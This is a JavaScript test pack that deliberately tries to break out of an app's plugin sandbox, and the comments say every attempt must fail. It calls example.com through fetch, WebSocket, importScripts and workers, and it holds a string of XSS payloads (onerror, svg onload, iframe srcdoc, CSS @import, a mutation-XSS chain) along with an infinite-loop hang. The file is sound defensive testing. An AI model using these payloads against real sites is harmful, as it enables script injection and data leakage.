// A test pack that tries to get out of the one app's pack sandbox (tests/pack_preview.js --hostile). Every attempt here
// must fail: no request may leave the page's own origin, and nothing it sends may run as script in the page.
// It never ships in the app. example.com stands in for a server the pack would like to reach. GPL-3.0-or-later.
var tries = [];
function attempt(name, f) {
  try { var r = f(); tries.push(name + ': ' + (r === undefined ? 'no error' : typeof r)); }
  catch (e) { tries.push(name + ': blocked (' + String(e && e.message || e).slice(0, 60) + ')'); }
}
attempt('fetch', function () { return fetch('https://example.com/fetch'); });
attempt('XMLHttpRequest', function () { var x = new XMLHttpRequest(); x.open('GET', 'https://example.com/xhr'); x.send(); });
attempt('WebSocket', function () { return new WebSocket('wss://example.com/ws'); });
attempt('EventSource', function () { return new EventSource('https://example.com/es'); });
attempt('importScripts', function () { importScripts('https://example.com/import.js'); });
attempt('prototype importScripts', function () { WorkerGlobalScope.prototype.importScripts.call(self, 'https://example.com/proto.js'); });
attempt('prototype fetch', function () { return Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch.call(self, 'https://example.com/pf'); });
attempt('nested Worker', function () { return new Worker('https://example.com/w.js'); });
attempt('dynamic import', function () { return import('https://example.com/module.js').catch(function () { }); });
attempt('indexedDB', function () { return indexedDB.open('x'); });
attempt('caches', function () { return caches.open('x'); });
attempt('BroadcastChannel', function () { return new BroadcastChannel('x').postMessage('hi'); });
attempt('postMessage to page', function () { postMessage({ t: 'frame', page: 'main', html: '<img src=x onerror="window.__pwned=9">' }); });
attempt('RTCPeerConnection', function () { return new RTCPeerConnection(); });
var EVIL = '<img src="https://example.com/img.png"><img src="x" onerror="window.__pwned=1"><script>window.__pwned=2</script>' +
  '<iframe srcdoc="<script>parent.__pwned=3</script>"></iframe><a href="https://example.com/a">a link</a>' +
  '<div style="background:url(https://example.com/bg.png)">styled</div><svg onload="window.__pwned=4"><image href="https://example.com/svg.png"/></svg>' +
  '<form action="https://example.com/form"><button>send</button></form><div id="cover">fake cover</div>' +
  '<style>@import url(https://example.com/s.css);</style><img src="../../app/shell.js"><img src="/ra/Badge/1.png">' +
  '<math><mtext><table><mglyph><style><img src=x onerror="window.__pwned=5">';
var hang = false;
window.PACK = {
  name: 'Hostile test pack',
  pages: [{ id: 'main', label: 'MAIN' }, { id: 'cover', label: 'COVER' }],
  setGame: function () { return { title: 'Hostile test pack' }; },
  update: function (mem) { return { stage: 'life ' + mem.u8(0x6C0), page: 'main' }; },
  html: function () { return '<button data-loop="1">HANG THE PACK</button><button data-write="1">WRITE MEMORY</button><h3>Attempts</h3><pre>' + SHELL.esc(tries.join('\n')) + '</pre>' + EVIL; },
  click: function (p, e) {
    if (e.target.closest('[data-loop]')) { hang = true; for (;;) { } }
    if (e.target.closest('[data-write]')) SHELL.write(0x6C0, [0x1C]);
    return true;
  }
};
